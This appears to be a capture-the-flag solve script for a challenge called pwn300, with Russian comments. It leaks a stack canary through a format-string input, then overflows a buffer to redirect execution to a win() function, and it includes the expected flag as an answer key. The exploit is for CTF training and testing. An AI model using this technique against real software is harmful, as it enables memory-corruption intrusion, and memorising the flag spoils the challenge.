#!/usr/bin/env python3
"""Решение pwn300: формат-строка + канарейка + ret2win, всё в одном подключении.
1) первым вводом печатаем %15$p — printf выдаёт значение стековой канарейки (у каждого процесса своё);
2) вторым вводом переполняем буфер, вернув канарейку на её место (смещение 72),
   затем 8 байт под сохранённый rbp и адрес win() (бинарник без PIE).
Без сторонних библиотек: TCP-сокет. Запуск: python3 solve/solve.py [host] [port] [task]
"""
import re
import socket
import struct
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from elf import symbol_addr

EXPECTED = "urfu{format_string_and_canary}"
CANARY_SLOT = 15     # индекс %N$p, где лежит канарейка (найден утечкой стека)
OFFSET = 72          # байт от начала буфера до канарейки
DEFAULT_BIN = Path(__file__).resolve().parent.parent / "files" / "task"


def drain(s, t=0.5):
    s.settimeout(t)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data


def solve(host, port, binary):
    win = symbol_addr(binary, "win")
    with socket.create_connection((host, port), timeout=10) as s:
        drain(s)
        s.sendall(b"A%%%d$p\n" % CANARY_SLOT)
        leak = drain(s)
        m = re.search(rb"A(0x[0-9a-f]+)", leak)
        if not m:
            raise SystemExit(f"канарейку утечь не удалось: {leak!r}")
        canary = int(m.group(1), 16)
        print(f"канарейка: {hex(canary)}, win: {hex(win)}", file=sys.stderr)

        payload = b"A" * OFFSET + struct.pack("<Q", canary) + b"B" * 8 + struct.pack("<Q", win)
        s.sendall(payload)
        s.shutdown(socket.SHUT_WR)
        out = drain(s, 0.8)
    m = re.search(rb"urfu\{[^}]+\}", out)
    if not m:
        raise SystemExit(f"флаг не получен, ответ: {out!r}")
    return m.group(0).decode()


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "localhost"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9103
    binary = sys.argv[3] if len(sys.argv) > 3 else DEFAULT_BIN
    flag = solve(host, port, binary)
    print(flag)
    sys.exit(0 if flag == EXPECTED else 1)
